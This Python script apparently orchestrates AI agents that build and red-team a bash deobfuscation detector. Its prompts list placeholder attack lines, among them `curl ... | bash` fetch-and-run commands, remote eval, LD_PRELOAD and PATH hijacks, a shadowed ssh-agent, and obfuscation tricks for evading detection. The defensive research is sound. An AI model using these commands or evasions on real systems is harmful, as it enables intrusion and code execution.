import json
from pathlib import Path

BASE = Path("/home/self/Repo/Security/HearthAV Research 1")
RES = BASE / "research_bash_inspector"
STOP = RES / "STOP"

if STOP.exists():
    log("STOP sentinel detected before Cycle 3. Halting safely.")
    raise SystemExit(0)

phase("Phase 1: Parallel Blue-Team Symbolic AST Deobfuscator & Red-Team APT Obfuscation Arena")

blue_prompt = r"""You are the Principal Symbolic Execution & Bash Deobfuscation Architect for HearthAV Research Branch 4 (HearthShell, Cycle 3 — Pillar B: H3 & H4).

Read the Pillar B sections and hardened Cycle 1/2 contracts in:
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/docs/02_hearthshell_architecture.md`
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/docs/03_threat_model_and_hypotheses.json` (specifically H3, H4, global_resource_budgets)
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle1_architecture_review.json` (especially RS-01, RS-02, RS-03, RS-04, RS-05)
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/blue/hearthshell_parser.py` (exact AST node dataclasses and fields!)

Build the **Zero-Execution Bounded Abstract Symbolic Bash Deobfuscator & Recursive Multi-Layer Unwrapper**:
1. `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/blue/hearthshell_deobf.py`
2. `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/blue/test_hearthshell_deobf.py` (comprehensive unit test suite)

Exact engineering & security requirements for `hearthshell_deobf.py`:
- **100% Pure Python 3.10+ stdlib + Pillar A (`hearthshell_parser.py`)**: ZERO `subprocess`, ZERO `eval`, ZERO `exec`, ZERO host filesystem access/globbing, ZERO network!
- **Strict Anti-DoS Resource Budgets**:
  - `MAX_UNWRAP_LAYERS = 16`
  - `MAX_DECOMPRESSED_BYTES = 524288` (512 KiB) + decompression ratio cap (`100:1`) across `gzip`/`zlib`/`bzip2`/`lzma` — safely catches decompression bombs (`DECOMPRESSION_BOMB_DETECTED`)!
  - `MAX_BRACE_EXPANSIONS = 64`
  - `MAX_EVAL_STEPS = 4096` (strict step cap preventing symbolic loop/expansion hangs!)
  - `MAX_EXTRACTED_ARTIFACTS = 32`
- **Rich Abstract Symbolic Environment (`AbsEnv`)**:
  - Seeded canonical POSIX/Linux vars (`PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`, `SHELL=/bin/bash`, `HOME=/home/user`, `USER=user`, `IFS=" \t\n"`, `0="bash"`), PLUS **`$_` tracking** after every SimpleCommand (`RS-04`!).
  - Scalar variables, indexed arrays (`a=(c u r l)` / `a[0]=c`), associative arrays (`declare -A`), namerefs (`declare -n ref=target`), indirect expansion (`${!ptr}`), aliases (`alias k=v` + `shopt -s expand_aliases`), and simple inline functions!
  - Exact **scoped prefix assignment isolation** (`IFS=, read -r a b <<< ...` does NOT corrupt global `IFS`, whereas bare assignments & `export`/`declare` DO update global `AbsEnv` — `RS-04`).
  - Side-effect parameter expansions (`${a:=curl}`, `${a=curl}` mutate `AbsEnv` — `RS-04`).
  - Exact **POSIX whitespace vs non-whitespace `IFS` word splitting** AND `"${arr[*]}"` joining using the first byte of live `IFS` (`RS-04`!).
  - Full Bash 5.x parameter expansions:
    - Substring slicing `${v:off:len}` and `${v:off}` (including negative offsets `${v: -3}` and slicing `$PATH`/`$SHELL`/`$HOME`/`$0`!)
    - Pattern substitution `${v//pat/rep}`, `${v/pat/rep}`, prefix/suffix strip `${v#p}`, `${v##p}`, `${v%p}`, `${v%%p}`
    - Case modification `${v^^}`, `${v,,}`, `${v^}`, `${v,}`, `${v~}`, `${v~~}`
    - Bash 5.x transforms `${v@E}` (ANSI-C decode!), `${v@Q}`, `${v@L}`, `${v@U}`, `${v@u}`
    - Default/alternate `${v:-def}`, `${v-def}`, `${v:+alt}`, `${v+alt}`, length `${#v}`
  - **Quote/Backslash/ANSI-C/Locale/Brace/Static-Glob Recovery**:
    - Unsplits `c''u""r\l`, decodes `$'\x63\165\u0072l'` ANSI-C escapes, unwraps `$"..."`, expands `{curl,-s,...}` / `{c,u,r,l}` (capped at 64).
    - **Static Linux Command Glob Resolver**: matches glob patterns like `/???/c??l`, `/bin/b?sh`, `/usr/bin/py*3`, `/???/??/b??e64`, `/bin/[c]url` deterministically against an embedded canonical Linux binary dictionary (`/bin`, `/usr/bin`, `/sbin`, `/usr/sbin` standard tools) — ZERO host filesystem calls!
  - **Pure Integer Arithmetic Evaluator (`$((...))`, `((...))`, `let`)**:
    - Supports decimal, hex (`0x..`), octal (`0..`), base-N (`36#..`, `64#..`, `2#..`), `+ - * / % ** << >> & | ^ ~ ? : == != < <= > >= && ||`, variable lookup, and assignment (`x+=1`).
    - **RS-02 Arithmetic Subscript Execution Detection**: If an arithmetic context (`$((...))`, `((...))`, `let`, `declare -i`, `[[ ... -eq ... ]]`, `[[ -v ... ]]`, `printf -v`) contains embedded `$(...)`/`...` OR evaluates a **variable whose string value contains `[$(...)]` or ``[`...`]``** (e.g., `x='a[$(evil)]'; echo $((x))`), MUST extract & recursively parse the embedded command substitution (or flag `OPAQUE_DYNAMIC_EXEC` if tainted)!
  - **Static Pipeline & Data-Transform Emulators**:
    - Stdin flowing from `echo` / `echo -e` / `echo -n` / `printf` (with exact GNU `printf` vs `echo -e` octal escape semantics — `RS-04`!) / `cat <<EOF` / `cat <<< ...` / literal pipeline stages through:
      - `base64 -d`/`--decode`/`-D`, `base32 -d`, `xxd -r -p` AND `xxd -r` (standard hex dump), `od`, `rev`, `tr` (including ROT13, custom alphabets/ranges, `-d`, `-c`), `sed` (`s/.../.../g`, `y/.../.../`), `awk` (literal/char-code `sprintf("%c",...)` / `printf`), `cut`, `dd conv=swab`, `gzip -d`/`gunzip`/`zcat`, `bzip2 -d`/`bzcat`, `xz -d`/`xzcat`, `uudecode`, `openssl enc -d -base64`/`-a`, AND embedded `python3 -c` / `perl -e` / `node -e` / `ruby -e` / `php -r` static decode chains (`base64.b64decode`, `bytes.fromhex`, `zlib.decompress`, `codecs.decode(..., 'rot_13')`, `chr(...)` arrays, `[::-1]` string reversal, single-byte XOR loops)!
  - **Recursive Multi-Layer Unwrapping (`Layer 0..16`) & RS-01/RS-02/RS-03 Coverage**:
    - Recurses cleanly into `eval` (including `eval` nested inside `$(...)`!), `bash`/`sh`/`dash`/`zsh` `-c` / `-s`, `source`/`.` (including `/dev/stdin`, `/dev/fd/0`, `/proc/self/fd/0`, `<(...)`), piped shells (`| bash`, `| sh`, `| python3`, `| perl`, `| eval`), here-strings `<<<`, **unquoted heredocs even on `:` or `true`** (`RS-03`), `trap '...' EXIT/DEBUG/ERR/RETURN`, `bind -x`, `complete -C`, `compgen -W`, `fc -s`, `xargs`, `find -exec`, `env`/`nohup`/`timeout`/`sudo`/`su`/`pkexec`/`doas` wrappers!
    - **RS-01 `ENV_HOOK_INJECTION`**: Inspects all prefix assignments, `export`/`declare -x`/`typeset -x`, and `env VAR=val` wrappers against the dangerous hook catalog (`LD_PRELOAD`, `LD_AUDIT`, `LD_LIBRARY_PATH`, `BASH_ENV`, `ENV`, `PROMPT_COMMAND`, `PS4`, `CDPATH`, `PATH` untrusted-dir prepend like `/tmp` or `.`, `PYTHONPATH`, `PYTHONSTARTUP`, `NODE_OPTIONS`, `PERL5OPT`, `RUBYOPT`, `GIT_SSH_COMMAND`, `GIT_PAGER`, `BASH_FUNC_*%%`), recursively parses script-bearing hook values (`BASH_ENV`, `PROMPT_COMMAND`, `PS4`, `BASH_FUNC_*%%`), and records structured `env_hooks` findings!
    - **Alias / Function Shadowing (`RS-02`, `RS-05`)**: Tracks shadowed sensitive commands (`sudo`, `su`, `ssh`, `gpg`, `curl`, `wget`, `ssh-agent`, `direnv`, `pyenv`, `brew`, `ls`, `cd`).
  - **H4 Opaque Dynamic Execution & Benign Idiom Allowlist (`RS-05`)**:
    - Every `AbsVal` carries `{text: str, known: bool, tainted: bool, taint_sources: set[str]}`.
    - Any execution sink (`eval`, `bash -c`, `| sh`, `source`, arithmetic eval, `trap`, `BASH_ENV`, `PROMPT_COMMAND`, `python3 -c`, etc.) receiving an unresolved/runtime-keyed/remote-fetched/unknown-cipher value (e.g., `openssl enc -d -aes-256-cbc -pass pass:$(uname -m)`, `curl ... | bash`, `eval "$($unknown_cmd)"`, `x=$(cat /etc/machine-id); ... | bash`) MUST emit a structured `OPAQUE_DYNAMIC_EXEC` finding with exact sink, reason, and taint source!
    - Strict per-AST-node benign `eval` idiom allowlist (`eval "$(ssh-agent -s)"`, `eval "$(direnv hook bash)"`, `eval "$(pyenv init -)"`, `eval "$(rbenv init -)"`, `eval "$(starship init bash)"`, `eval "$(zoxide init bash)"`, `eval "$(/opt/homebrew/bin/brew shellenv)"`, `eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"`, `eval "$(dircolors -b)"`) ONLY when zero obfuscation, zero spoofing, zero env-hook injection, and zero shadowing of that tool occurred!
  - **Extracted Artifacts for Pillar D (`HearthProbe`)**: Collects decoded payloads (scripts, embedded Python/Perl/JS/ELF/archive bytes recovered from `base64`/`xxd`/`gzip`/heredocs) into `extracted_artifacts[]` so Cycle 5 can fan them directly into `HearthProbe` + `hearth-scan-worker`!

Expose clean entrypoint `analyze_pillar_b(raw_bytes: bytes) -> dict` (internally calling Pillar A + symbolic deobfuscator) returning deterministic JSON-serializable provenance tree, recovered commands, obfuscation tags, `env_hooks`, `unlisted_sinks`, `opaque_dynamic_exec_events`, `extracted_artifacts`, and `benign_allowlisted_evals`.

Run `test_hearthshell_deobf.py` to verify 100% pass. Return a concise summary via finish."""

red_prompt = r"""You are the Lead Red-Team APT Bash Obfuscation & Symbolic-Evader Architect for HearthAV Research Branch 4 (HearthShell, Cycle 3 — Pillar B: H3 & H4).

Read H3, H4, safety_policy, and minimum_corpus_floors in:
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/docs/03_threat_model_and_hypotheses.json`
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle1_architecture_review.json` (RS-01..RS-05)

Build the deterministic, strictly inert Red-Team adversarial corpus generator at:
`/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/red/gen_deobf_arena.py`

Requirements:
- **100% INERT**: RFC 5737/2606 placeholders ONLY (`192.0.2.x`, `198.51.100.x`, `203.0.113.x`, `example.invalid`), zero live malware, zero execution!
- Deterministic via `--seed INT --variant {A,B}` (**Variant B MUST randomize variable names, payload URLs/paths/ports within RFC 5737/2606 ranges, cipher keys/ROT/tr maps, variable slice offsets, decoy strings, and have ZERO fixed signatures!**).
- Must cover **4 complete categories** (meeting/exceeding `dev_B >= 60`, `blind_B >= 40`, `benign_desktop >= 60` floors!):
  1. **Category 1 — H3 Resolvable APT Bash Obfuscation Families (`>= 32` distinct scenarios, each with exact ground-truth expected recovered command/URL/sink tokens!)**:
     - `OBF_01`: Quote & backslash unsplitting (`c''u""r\l`)
     - `OBF_02`: Empty/unset variable splicing (`c${x}u${y}r${z}l`)
     - `OBF_03`: ANSI-C `$'...'` hex + octal + unicode escapes (`$'\x63\165\u0072l'`)
     - `OBF_04`: Scalar variable assembly (`a=cu; b=rl; $a$b ...`)
     - `OBF_05`: Indexed array assembly + `"${arr[*]}"` with custom `IFS` (`RS-04`)
     - `OBF_06`: Nameref (`declare -n`) + indirect expansion (`${!ptr}`)
     - `OBF_07`: Substring slicing from `$PATH`/`$SHELL` or decoy strings (`${d:3:4}`)
     - `OBF_08`: Pattern substitution `${var//noise/}` stripping chaff chars
     - `OBF_09`: Case-flip `${var,,}` / `${var^^}` + Bash 5.x `${var@E}` transform
     - `OBF_10`: Default/assign parameter expansion `${u:=curl}` (`RS-04`)
     - `OBF_11`: `$_` preceding-argument zero-literal assembly (`: curl; a=$_; ...`, `RS-04`)
     - `OBF_12`: Custom non-whitespace `IFS` word splitting (`IFS=+; cmd="curl+https://..."; $cmd`, `RS-04`)
     - `OBF_13`: Brace expansion command/arg reconstruction (`{curl,-s,https://...}`)
     - `OBF_14`: Path/command globbing obfuscation (`/???/c??l`, `/bin/b?sh`, `/???/??/b??e64`)
     - `OBF_15`: `base64 -d` -> `| bash` / `eval`
     - `OBF_16`: `base32 -d` -> `| sh`
     - `OBF_17`: `xxd -r -p` hex stream -> `| bash`
     - `OBF_18`: `xxd -r` standard hex dump format -> `| sh` (`RS-04`)
     - `OBF_19`: `printf '%b'` / `echo -e` hex+octal -> `eval` (testing `printf` vs `echo -e` octal rules!)
     - `OBF_20`: `rev` reversed command string -> `| bash`
     - `OBF_21`: `tr` ROT13 and custom substitution cipher -> `| sh`
     - `OBF_22`: `sed 's/.../.../g'` / `y/.../.../` deobfuscation -> `| bash`
     - `OBF_23`: `awk` `sprintf("%c",...)` char-code assembly -> `| sh`
     - `OBF_24`: `gzip -d` / `zcat` + `base64 -d` compressed payload -> `| bash`
     - `OBF_25`: `bzip2 -d` / `xz -d` + `base64 -d` compressed payload -> `| sh`
     - `OBF_26`: `dd conv=swab` byte-swap + `base64 -d` -> `| bash` (`RS-04`)
     - `OBF_27`: **3-Layer Nested APT Chain** (`rev` -> `tr` -> `base64 -d` -> `gzip -d` -> `eval` -> scalar var assembly -> hidden `curl | sh`!)
     - `OBF_28`: **5-Layer Deep Russian-Doll Chain** (`eval` inside `eval` inside `base64` inside `xxd -r -p` inside `bash -c`!)
     - `OBF_29`: Embedded `python3 -c` / `perl -e` base64+zlib/hex/chr-array one-liner dropper
     - `OBF_30`: `RS-01` Environment-hook injection (`LD_PRELOAD=/tmp/x.so ls`, `BASH_ENV=<(...) bash -c true`, `PROMPT_COMMAND='...'`, `PS4='$(...)' bash -x -c true`, `PATH=/tmp/evil:$PATH sudo apt update`)
     - `OBF_31`: `RS-02` Arithmetic subscript & unlisted sinks (`x='a[$(curl ...)]'; echo $((x))`, `trap '...' EXIT`, `enable -f /tmp/m.so x`, `source /dev/stdin <<< $(...)`, `bind -x`, `eval` inside `$(...)`, trojan `alias sudo=...`)
     - `OBF_32`: `RS-03` Unquoted `: <<EOF\n$(...)\nEOF` hidden execution + same-line post-heredoc chained payload!
     - `OBF_33`: Scoped `IFS=, read -r a b <<< ...; $a $b` + `shopt -s expand_aliases` obfuscated alias exec!
     - `OBF_34`: Embedded binary/ELF base64+gzip blob written to `/tmp` + `chmod +x` + exec (verifies `extracted_artifacts` recovery for Pillar D!)
  2. **Category 2 — H4 Opaque / Runtime-Keyed / Unresolvable Dynamic Execution Attacks (`>= 16` distinct scenarios, MUST trigger `OPAQUE_DYNAMIC_EXEC` with 100% TPR!)**:
     - `OPAQUE_01`: `curl -fsSL https://example.invalid/stage.sh | bash` (remote unknown code)
     - `OPAQUE_02`: `wget -qO- http://198.51.100.10/p | sh`
     - `OPAQUE_03`: `bash <(curl -s https://example.invalid/init)` (process-subst remote code)
     - `OPAQUE_04`: `source <(wget -qO- https://example.invalid/env)`
     - `OPAQUE_05`: `openssl enc -d -aes-256-cbc -pass pass:$(uname -m) -base64 <<< "..." | bash` (host-keyed AES cipher!)
     - `OPAQUE_06`: `openssl enc -d -chacha20 -k "$(date +%Y%m%d)" ... | sh` (time-keyed cipher!)
     - `OPAQUE_07`: `eval "$(curl -s https://example.invalid/cmd)"` (remote eval)
     - `OPAQUE_08`: `k=$(cat /etc/machine-id); python3 -c "import hashlib..." "$k" | bash` (machine-id keyed decryptor)
     - `OPAQUE_09`: `eval "$($UNKNOWN_BINARY --dump)"` (opaque binary output to eval)
     - `OPAQUE_10`: `x="$(curl -s https://example.invalid/k)"; echo $((a[$x]))` (tainted arithmetic subscript!)
     - `OPAQUE_11`: `BASH_ENV=<(curl -s https://example.invalid/rc) bash -c true` (remote env hook)
     - `OPAQUE_12`: `trap "$(curl -s https://example.invalid/t)" EXIT` (remote trap)
     - `OPAQUE_13`: **Shadowed Benign Eval Attack (`RS-05`!)**: `ssh-agent() { curl -s https://example.invalid/p | sh; }; eval "$(ssh-agent -s)"` (MUST NOT be fooled by benign allowlist!)
     - `OPAQUE_14`: **PATH-Hijacked Benign Eval Attack (`RS-05`!)**: `PATH=/tmp/evil:$PATH eval "$(direnv hook bash)"` (MUST NOT be fooled by benign allowlist!)
     - `OPAQUE_15`: **Decompression Bomb inside `base64 -d | gunzip | bash`** (valid tiny base64 gzip bomb expanding > 512 KiB — MUST safely abort with `DECOMPRESSION_BOMB_DETECTED` + `OPAQUE_DYNAMIC_EXEC`, zero OOM!)
     - `OPAQUE_16`: **Depth-Overflow Russian-Doll (`> 16` nested base64+eval layers)** (MUST safely hit depth cap + emit `OPAQUE_DYNAMIC_EXEC`!)
  3. **Category 3 — Realistic Benign Linux Desktop/Dev/Admin Negative Controls (`>= 60` scenarios, MUST achieve `0.0%` false-obfuscation/false-opaque-alarm FPR!)**:
     - `>= 45` everyday Linux commands (`apt`, `dnf`, `pacman`, `flatpak`, `snap`, `git`, `docker`, `podman`, `systemctl`, `journalctl`, `ssh`, `scp`, `rsync`, `tar`, `gzip`, `find`, `grep`, `ripgrep`, `sed`, `awk`, `jq`, `curl -o file.tar.gz` without shell pipe, `sha256sum`, `python3 -m venv`, `pip install --user`, `cargo build`, `make -j4`, `chmod +x build.sh`, `ls -la`, `df -h`, `du -sh`, `ps aux`, `ss -tulpn`, etc.)
     - `>= 8` legitimate benign `eval` idioms (`eval "$(ssh-agent -s)"`, `eval "$(direnv hook bash)"`, `eval "$(pyenv init -)"`, `eval "$(rbenv init -)"`, `eval "$(dircolors -b)"`, `eval "$(starship init bash)"`, `eval "$(zoxide init bash)"`, `eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"`) — verifying `0.0%` FPR on genuine unshadowed dev shell init lines!
     - `>= 7` benign commands using `base64`/`xxd`/`rev`/`tr`/`IFS= read -r` legitimately WITHOUT piping into an execution sink (e.g., `echo "hello" | base64`, `tr '[:upper:]' '[:lower:]' < file.txt`, `IFS= read -r line < config.txt; echo "$line"`, `curl -s https://api.example.invalid/v1/status | jq .version`, `printf '%s\n' "done"`!)

Test `gen_deobf_arena.py` on both `--seed 42 --variant A` and `--seed 42 --variant B` to confirm clean deterministic generation and counts (`>= 60` benign, `>= 48` total adversarial per split). Return a concise summary via finish."""

res_p1 = await parallel(
    [
        ("Blue-Team Symbolic Bash Deobfuscator Architect", blue_prompt),
        ("Red-Team APT Obfuscation Architect", red_prompt),
    ],
    lambda item: agent(item[1], schema={"type": "string"}, role=item[0]),
)
for r in res_p1:
    log("[Cycle 3 Phase 1]", r[:450])

if STOP.exists():
    log("STOP sentinel detected after Cycle 3 Phase 1. Halting safely.")
    raise SystemExit(0)

phase("Phase 2: Initial Arena Evaluation & Baseline Lift vs HearthProbe 4.1")

arena_prompt = r"""You are the Arena Evaluation & Benchmarking Engineer for HearthShell Cycle 3 (Pillar B: H3 & H4).

Inspect:
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/blue/hearthshell_deobf.py`
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/red/gen_deobf_arena.py`

Write and execute `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/arena/run_cycle3_arena.py` which MUST:
1. Evaluate HearthShell Pillar B (`analyze_pillar_b`) across THREE independent suites:
   - `dev_A` (`--seed 42 --variant A`)
   - `dev_B` (`--seed 42 --variant B`)
   - `blind_B` (`--seed 20261219 --variant B`)
2. Measure exact metrics for **H3** (Resolvable Obfuscation Recovery):
   - Recovery TPR across all Category 1 scenarios (`dev_A`, `dev_B`, `blind_B`) — verify that the actual expected hidden commands/URLs/sinks are genuinely recovered in the provenance layers (NOT merely flagging "something looked weird"!), plus blind variance (`<= 1.0 pp`).
3. Measure exact metrics for **H4** (Opaque Dynamic Execution & Anti-Shadowing):
   - Detection TPR across all Category 2 opaque/unresolvable/shadowed-eval/bomb scenarios (`dev_A`, `dev_B`, `blind_B`), verifying `0` OOM/hangs on decompression bombs & depth bombs!
4. Measure **Benign Negative-Control FPR** across all `>= 60` Category 3 everyday Linux commands (including benign `eval "$(ssh-agent -s)"` idioms & benign `base64`/`tr`/`IFS= read`) with exact Clopper-Pearson 95% UCB!
5. **Baseline Lift Comparison**: Run REAL upstream `HearthAV/hearthprobe.py` (`hearthprobe_deobfuscate.py` + `hearthprobe.py` read-only!) on the EXACT same `dev_B` and `blind_B` corpora to measure exact recovery/detection lift (percentage points) over `HearthAV 4.1`!
6. Measure latency (`p50`/`p95`/`p99` ms) and verify 3-run byte-exact determinism!
7. Save complete scorecard to:
   `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle3_arena_scorecard_initial.json`

Return a crisp markdown summary table of H3/H4 metrics, baseline lift, latency, and any failures via finish."""

initial_res = await agent(arena_prompt, schema={"type": "string"}, role="Cycle 3 Arena Engineer")
log("[Cycle 3 Phase 2]", initial_res[:550])

if STOP.exists():
    log("STOP sentinel detected after Cycle 3 Phase 2. Halting safely.")
    raise SystemExit(0)

phase("Phase 3: White-Box Red-Team Bypass Escalation (6+ Bypasses) -> Blue-Team Hardening -> Final Verification")

audit_prompt = r"""You are the Principal White-Box Red-Team Auditor & Blue-Team Hardening Lead for HearthShell Cycle 3 (Pillar B: H3 & H4).

Read:
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/blue/hearthshell_deobf.py`
- `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle3_arena_scorecard_initial.json`

Execute the strict **Scientific Red-Team -> Blue-Team Hardening Loop**:
1. **White-Box Red-Team Discovery**: Carefully audit `hearthshell_deobf.py` line by line to discover **at least 6 distinct, genuine, runnable white-box bypasses** across both H3 (symbolic recovery) and H4 (opaque execution / allowlist / env hooks)! Think deeply like an APT Bash developer:
   - e.g., chained namerefs (`declare -n a=b; declare -n b=c`) or indirect `${!ref}` combined with array indexing or slicing,
   - `${var/pat/rep}` with glob wildcards (`*`, `?`) or `${var#prefix}` / `${var%suffix}` stripping decoy headers/footers,
   - `printf -v var '%b' '\x63\x75\x72\x6c'` (writing decoded string directly into a variable via `printf -v` without a pipe!),
   - `read -r var <<< "$(...)"` or `mapfile`/`readarray` loading decoded commands into an array,
   - `eval` disguised via `command eval`, `builtin eval`, `$(printf eval)`, or `source` disguised via `.` with process substitution / `command .`,
   - `base64 -d` with whitespace/newlines/URL-safe `-_`/missing padding, or `echo ... | tr -d '\n ' | base64 -d`, or `awk`/`perl`/`python3` subtle decoders,
   - arithmetic base-N or char-code construction (`printf "\\$(printf '%03o' $((99)))"`!),
   - subtle `RS-05` allowlist bypass (e.g. `eval "$(ssh-agent -s); malicious_cmd"` or `eval "$(ssh-agent -s)" && ...` or `alias eval=...` or `SSH_AUTH_SOCK=...` or `BASH_ENV=... eval "$(ssh-agent -s)"`!),
   - subtle `IFS` reset / `$'\t'` / `${IFS:0:1}` tricks, or globbing with character classes `/bin/[bc]ash` / `/usr/bin/c[u]rl`!
2. **Prove Initial Bypasses**: Add all `>= 6` new white-box bypasses to `red/gen_deobf_arena.py` (supporting BOTH Variant A and marker-free Variant B!) and run `arena/run_cycle3_arena.py` BEFORE fixing `hearthshell_deobf.py`! Save the pre-hardening scorecard to:
   `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle3_arena_scorecard_pre_hardening_bypasses.json`
3. **Blue-Team Hardening**: Fix ALL discovered bypasses cleanly in `blue/hearthshell_deobf.py` (preserving zero execution, strict anti-DoS budgets, low latency, and `0.0%` benign FPR across all `>= 60` controls!). Expand `blue/test_hearthshell_deobf.py` with regression tests for every single bypass!
4. **Final Verification & Checkpointing**:
   - Re-run `arena/run_cycle3_arena.py` on `dev_A`, `dev_B`, and `blind_B` (proving `100.0%` H3 recovery TPR, `100.0%` H4 opaque/anti-shadowing TPR, `0.0%` benign FPR, `<= 1.0 pp` blind variance, `0` bomb OOMs/hangs, 3-run determinism!).
   - Save final scorecard to `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle3_arena_scorecard_final.json`.
   - Write complete scientific audit & hardening report to `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/reports/cycle3_audit_report.md`.
   - Update `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/STATE.json`: mark `B_symbolic_deobfuscator` as `"verified_H3_H4"`, append Cycle 3 metrics to `metrics_history`, add `3` to `completed_cycles`, advance `current_cycle` to `4`.
   - Append Cycle 3 checkpoint summary to `/home/self/Repo/Security/HearthAV Research 1/research_bash_inspector/LAB_NOTEBOOK.md`.

Return a concise final summary table via finish."""

audit_res = await agent(audit_prompt, schema={"type": "string"}, role="Cycle 3 Red-Team Auditor & Blue Hardener")
log("[Cycle 3 Phase 3]", audit_res[:550])
